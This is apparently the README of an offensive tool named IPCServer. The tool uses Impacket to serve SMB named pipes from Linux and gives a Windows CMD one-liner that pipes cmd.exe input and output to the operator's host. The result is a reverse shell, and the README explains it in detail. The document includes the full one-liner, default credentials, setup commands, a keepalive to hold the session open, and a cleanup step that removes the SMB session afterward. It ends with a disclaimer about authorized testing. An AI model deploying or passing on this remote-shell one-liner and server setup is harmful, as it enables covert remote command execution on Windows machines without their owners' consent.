# IPCServer

IPCServer exposes a Linux terminal through two authenticated SMB named pipes.
It uses Impacket for SMB2 and NTLM authentication, publishes the pipes under
`IPC$`, and bridges them to standard input and output.

```text
Windows CMD stdout -> SMB inbound pipe  -> Linux terminal
Windows CMD stdin  <- SMB outbound pipe <- Linux terminal
```

## Usage

```bash
python3 ipcserver.py --listen eth1 --keepalive 30
```

Copy-paste the generated one-liner on the target. The keep-alive counter is in the title of the server window.

## Demonstration

![IPCServer demonstration](./evidence.png)

## Requirements

- Linux
- Python 3.10 or newer
- TCP port 445 available
- Root or `CAP_NET_BIND_SERVICE` when binding port 445
- A Windows client that can reach the Linux host

Samba or another SMB server must not already be listening on port 445.

## Installation

```bash
git clone https://github.com/ph0neh0me/IPCServer-CMD-Reverse-Shell.git
cd IPCServer-CMD-Reverse-Shell

python3 -m venv .venv
. .venv/bin/activate
python3 -m pip install -r requirements.txt
```

## Quick start

Start IPCServer:

```bash
sudo .venv/bin/python ipcserver.py
```

The demonstration credentials are:

```text
username: default
password: Default123@
```

IPCServer displays the corresponding client commands at startup using the
placeholder `SERVER-IP`. Replace it with the Linux hostname or IP address that
the Windows machine can reach.

`--listen` accepts either an IPv4 address or a Linux interface name. To bind to
an interface and automatically put its IPv4 address into the Windows command:

```bash
sudo .venv/bin/python ipcserver.py --listen tun0
```

IPCServer resolves the supplied interface's IPv4 address, binds SMB only to
that address, and inserts it into the generated Windows command. The interface
name is not hardcoded. Passing an address works the same way:

```bash
sudo .venv/bin/python ipcserver.py --listen 192.168.1.50
```

When omitted, `--listen` defaults to `0.0.0.0` and the generated command uses
the placeholder `SERVER-IP`.

On Windows, open Command Prompt. Replace `SERVER-IP` with the Linux address and
run the complete connection sequence as one command:

```bat
net use \\SERVER-IP\IPC$ /delete /y >nul 2>&1 & net use \\SERVER-IP\IPC$ "Default123@" /user:default && cmd.exe /d /q <\\SERVER-IP\pipe\NamedPipeLab-Out >\\SERVER-IP\pipe\NamedPipeLab-In 2>&1 & net use \\SERVER-IP\IPC$ /delete /y >nul 2>&1
```

## Connection behavior

The result is a bidirectional command connection implemented entirely with
standard CMD redirection:

```text
Linux stdin  -> NamedPipeLab-Out -> cmd.exe stdin
Linux stdout <- NamedPipeLab-In  <- cmd.exe stdout + stderr
```

Commands typed in the IPCServer terminal become input for the redirected
`cmd.exe`. Both CMD output streams return to IPCServer because `2>&1` merges
stderr into stdout before stdout enters the inbound pipe. Programs launched by
CMD inherit those redirected standard handles, so starting PowerShell inside
the connection works as well.

This is not a PTY or a Windows pseudoconsole. CMD has pipe handles for stdin,
stdout, and stderr instead of a console handle. Command execution, pipelines,
child processes, and line-based prompts work, but console-specific behavior is
not reproduced. In particular, the connection does not carry terminal resize
events, Windows console control events, raw key input, or a screen buffer.
Full-screen console programs and programs that require ConPTY may therefore
behave differently. PowerShell will report its standard streams as redirected.

## One-liner breakdown

The generated line is a sequence of three command types, with the cleanup
command used at both ends of the session.

### 1. Remove an existing SMB session

```bat
net use \\SERVER-IP\IPC$ /delete /y >nul 2>&1
```

Windows reuses SMB sessions and cached credentials for a server. If the client
already connected to the same address with another username, a later command
can keep using that session or fail because Windows does not allow conflicting
credential sets for the same server. Deleting the `IPC$` connection ensures
the next command performs a new SMB session setup with the username and
password shown in the one-liner.

`/y` suppresses the confirmation prompt. `>nul 2>&1` hides the expected error
when no previous connection exists. The following single `&` is intentional:
authentication must still be attempted even if there was nothing to delete.

### 2. Authenticate to IPC$

```bat
net use \\SERVER-IP\IPC$ "Default123@" /user:default
```

`IPC$` is the SMB inter-process communication share used for named-pipe
connections. Before Windows can open `\\SERVER-IP\pipe\...`, it performs SMB
session setup and authenticates to the server. Windows normally offers the
current logon identity or an existing cached identity. The explicit `net use`
command instead supplies the credentials configured in IPCServer, which
Impacket validates from its in-memory credential table.

This command is followed by `&&`, so CMD starts only if SMB authentication
succeeds. The password is inline and is therefore visible in the command and
the client's command history.

### 3. Redirect CMD through the two pipes

```bat
cmd.exe /d /q <\\SERVER-IP\pipe\NamedPipeLab-Out >\\SERVER-IP\pipe\NamedPipeLab-In 2>&1
```

`\\SERVER-IP\pipe\NAME` is the UNC form of an SMB named pipe. Windows sends
the open, read, and write operations over the authenticated SMB connection to
`IPC$`. Impacket receives those operations and proxies each registered pipe to
the corresponding loopback TCP backend inside IPCServer; these are not Linux
FIFOs on disk.

- `< ...NamedPipeLab-Out` makes the outbound pipe CMD's standard input.
- `> ...NamedPipeLab-In` makes the inbound pipe CMD's standard output.
- `2>&1` sends CMD's standard error to the same inbound pipe.
- `/d` skips CMD AutoRun registry commands.
- `/q` disables command echo.

The command remains active until CMD exits or a pipe disconnects.

### Idle reads and the keepalive

Impacket's registered-pipe proxy handles an SMB pipe read synchronously: its
SMB request worker waits in `recv()` until the loopback backend supplies data.
If no command is typed, Windows has an outstanding SMB request with no response.
The Windows SMB client session timeout is normally 60 seconds, so the client
can discard the connection at roughly that point.

IPCServer completes the pending read every 30 idle seconds by sending one space.
CMD keeps it as leading whitespace for the next command and immediately starts
another pipe read. Unlike a `CRLF` heartbeat, the space does not submit an empty
command or cause CMD to print another prompt. Actual terminal input resets the
keepalive timer. While the outbound pipe is connected, the terminal/tab title
shows the remaining time, for example `IPCServer | keepalive in 18s`. The title
is updated with an ANSI OSC sequence, so it does not alter terminal output or
the bytes sent to CMD.

Change or disable the interval with:

```bash
sudo .venv/bin/python ipcserver.py --keepalive 45
sudo .venv/bin/python ipcserver.py --keepalive 0
sudo .venv/bin/python ipcserver.py --no-countdown
```

The keepalive is part of the CMD byte stream. If CMD launches a child program
that consumes stdin itself, that program receives the space. At a CMD or
PowerShell prompt, accumulated leading spaces do not change the command.

The space payload is deliberate. `CRLF` submits an empty command and makes CMD
print another prompt. A bare `CR` avoids the extra CMD prompt, but PowerShell
treats it as Enter; it can split a partially delivered PowerShell command and
prints another PowerShell prompt. NUL puts CMD into its `More?` continuation
state. Space is the least disruptive byte for the intended CMD transport.

## Operating assumptions and limits

- **The Linux input is a normal canonical terminal.** Typed characters remain
  in the terminal line buffer until Enter is pressed. A keepalive sent while a
  command is being typed therefore precedes the complete command as leading
  whitespace; it is not inserted between the typed characters.
- **Redirected or raw Linux stdin changes that behavior.** If another program
  feeds IPCServer in partial chunks, a keepalive can appear between chunks and
  alter the resulting input. Use `--keepalive 0` for an unmodified byte stream.
- **CMD is the transport endpoint.** The generated command starts
  `cmd.exe /d /q` and redirects its three standard handles. Child processes,
  including PowerShell, inherit those handles; they do not establish their own
  SMB connections.
- **PowerShell prompts tolerate the space heartbeat.** Leading spaces are
  ignored when the next command is parsed. `Read-Host`, confirmation prompts,
  REPLs, debuggers, and other programs that consume stdin directly receive the
  space as actual input.
- **This is not a pseudoconsole.** There is no ConPTY, screen buffer, terminal
  resize channel, raw key channel, or Windows console-control channel. The
  connection transports stdin, stdout, and stderr bytes.
- **Each pipe has one active backend connection.** IPCServer accepts later
  connections sequentially after the current client disconnects; it is not a
  multi-session shell server.
- **`--listen` is IPv4-only.** It accepts an IPv4 address or resolves the
  primary IPv4 address of a Linux interface. `0.0.0.0` listens on all IPv4
  interfaces and leaves `SERVER-IP` as a placeholder in the client command.
- **The SMB listener owns TCP 445.** Samba or another SMB implementation cannot
  use the same address and port at the same time. Binding a privileged port
  requires root or `CAP_NET_BIND_SERVICE`.
- **Credentials belong to Impacket, not the operating system.** IPCServer adds
  the configured NTLM credential to Impacket's in-memory SMB server. It does
  not create Linux or Windows accounts.
- **The inline password is parsed by CMD.** IPCServer quotes it and rejects
  double quotes, but the password remains visible in command history and
  process inspection.
- **The heartbeat is a compatibility workaround.** Impacket's registered-pipe
  proxy does not implement asynchronous SMB2 pending reads. A protocol-level
  implementation using `STATUS_PENDING` would remove the need to inject any
  application byte.

### Final cleanup

```bat
net use \\SERVER-IP\IPC$ /delete /y >nul 2>&1
```

After CMD exits, the last `&` advances to the repeated delete command. This
closes the authenticated `IPC$` session so a later run starts with a new SMB
login instead of inheriting the previous connection.

## Session teardown

There are two separate teardown paths: the Windows command chain and the Linux
server process.

On Windows, the redirected `cmd.exe` owns both named-pipe handles. Running
`exit` inside that CMD process closes its stdin, stdout, and stderr handles and
returns control to the outer Command Prompt that evaluated the one-liner. The
outer prompt then executes the final `net use /delete`. Removing the `IPC$`
connection discards the authenticated SMB session and any remaining handles
associated with it.

If the SMB server or either pipe disappears first, CMD sees EOF or a broken
redirected handle. Once the child CMD terminates, the outer prompt still
reaches the final cleanup because it is separated with `&`, not `&&`. Cleanup
therefore does not depend on the child returning a successful exit code.

On Linux, `Ctrl+C` delivers `SIGINT` to IPCServer's main thread. Shutdown is
performed in this order:

1. Close the active loopback backend sockets. Impacket's pipe-proxy workers
   immediately observe EOF instead of remaining blocked on a pipe transfer.
2. Wake and join the backend threads. Terminal input is polled with raw file
   descriptor I/O, so the outbound worker notices shutdown without remaining
   inside Python's buffered `stdin` reader.
3. Stop the SMB `serve_forever()` loop so no new clients are accepted.
4. Close the TCP 445 listening socket.
5. Wait briefly for the SMB thread to return.

Impacket normally waits for every request thread during `server_close()`. A
named-pipe request can remain blocked for the lifetime of its client, which
previously made shutdown wait indefinitely. IPCServer marks those request
workers as daemon threads, disables blocking-on-close, and bounds the SMB
shutdown wait to two seconds. This is why one `Ctrl+C` can tear down an active
session without waiting for the Windows side to disconnect first.

`SIGTERM` follows the same path. `SIGKILL` cannot run application cleanup; the
operating system closes the Linux sockets when the process is removed, and the
Windows side observes the dropped SMB connection.

## Custom credentials

Override the built-in credentials with:

```bash
sudo .venv/bin/python ipcserver.py \
  --username pipeuser \
  --password 'choose-a-long-password'
```

Then authenticate from Windows using the configured username:

```bat
net use \\192.168.1.50\IPC$ /user:pipeuser *
```

## Options

```text
--listen VALUE         IPv4 address or Linux interface (default: 0.0.0.0)
--port PORT            SMB port (default: 445)
--keepalive SECONDS    Whitespace interval (default: 30; 0 disables)
--no-countdown         Disable the terminal-title countdown
--username USER        SMB username (default: default)
--password PASSWORD    SMB password (default: Default123@)
--in-pipe NAME         Client-to-server pipe
--out-pipe NAME        Server-to-client pipe
--debug                Enable debug logging
```

See the complete built-in help:

```bash
python3 ipcserver.py --help
```

## How it works

Impacket owns the SMB listener and authenticates clients using its internal
credential database. IPCServer registers two named-pipe backends with
Impacket. Each pipe is proxied to a loopback TCP endpoint:

- `NamedPipeLab-In` copies received bytes to Linux standard output.
- `NamedPipeLab-Out` copies Linux standard input to the connected client.

Because authentication happens inside Impacket, IPCServer does not create or
modify Linux or Windows user accounts.

## Troubleshooting

### Port 445 is already in use

Check the current listener:

```bash
sudo ss -ltnp 'sport = :445'
```

Stop Samba or the conflicting service before starting IPCServer.

### Windows cached different credentials

Remove the existing connection before reconnecting:

```bat
net use \\192.168.1.50\IPC$ /delete /y
```

### Windows cannot reach the server

Confirm that TCP port 445 is allowed through the Linux firewall and that the
Windows machine can route to the Linux server address used in the UNC path.

## License

IPCServer is released under the MIT License. Impacket is a separate dependency
distributed under its own license.

## Disclaimer

This project is provided exclusively for educational purposes, security research, and authorized penetration testing. Any use of this software against systems without explicit authorization is strictly prohibited. The software is provided "AS IS", without warranty of any kind, express or implied. To the fullest extent permitted by applicable law, the author and contributors shall not be held liable for any damages, losses, legal consequences, or misuse arising from the use of this software. Users assume full responsibility for their actions and for ensuring compliance with all applicable laws and regulations.
